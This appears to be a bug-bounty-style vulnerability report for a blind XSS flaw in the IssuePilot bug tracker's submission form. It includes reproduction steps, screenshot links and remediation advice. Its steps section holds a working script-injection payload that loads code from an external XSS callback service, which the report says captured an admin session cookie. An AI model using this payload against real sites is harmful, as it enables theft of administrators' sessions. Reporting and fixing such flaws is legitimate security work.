## Title
Blind XSS - IssuePilot Bug Tracker
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://issuepilot.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the bug report submission flow. A submitted payload executes when the report is displayed on the admin dashboard and sends a callback to an XSS reporting service.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit https://issuepilot.pwnedbox.site/ and click **Submit bug**.
2. Enter the following payload in the **Bug title**, **Description**, **Steps to reproduce**, **Expected behavior**, and **Actual behavior** fields:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Select a severity and submit the bug report.
4. Sign in to the admin panel and view the bug reports dashboard.
5. Check the XSS reporting dashboard for a callback from the admin dashboard.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. IssuePilot homepage with the **Submit bug** button.

<img width="1920" height="971" alt="1" src="https://github.com/user-attachments/assets/f8868faa-9fc6-4752-85c1-0f25adccc655" />

2. Bug report form containing the payload in five fields.

<img width="1920" height="970" alt="2" src="https://github.com/user-attachments/assets/5b11942f-1627-430b-913c-aba8c539c132" />

3. Confirmation that the bug report was submitted.

<img width="1920" height="970" alt="3" src="https://github.com/user-attachments/assets/562cf0c0-04eb-45b5-9f06-a019a14060cf" />

4. Admin sign-in page.

<img width="1920" height="972" alt="4" src="https://github.com/user-attachments/assets/017873c5-947a-465e-a499-3c3af913dd4c" />

5. Submitted report displayed on the admin dashboard.

<img width="1920" height="967" alt="5" src="https://github.com/user-attachments/assets/0d7c7500-8d50-4188-b401-182ecca2f08c" />

6. XSS reporting dashboard showing callbacks from the admin dashboard.

<img width="1920" height="968" alt="6" src="https://github.com/user-attachments/assets/6fd2484e-ae95-44da-a8a5-3d125c393b15" />

7. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="972" alt="7" src="https://github.com/user-attachments/assets/c41b666a-4594-42f2-9c24-c3bcc8eeb05c" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can submit a bug report containing JavaScript that executes in an administrator’s browser. The script can access JavaScript-readable cookies, including the captured session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to bug report fields displayed in the admin panel.
2. Render user-supplied content as text rather than HTML.
3. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
4. Implement a restrictive Content Security Policy as an additional layer of protection.
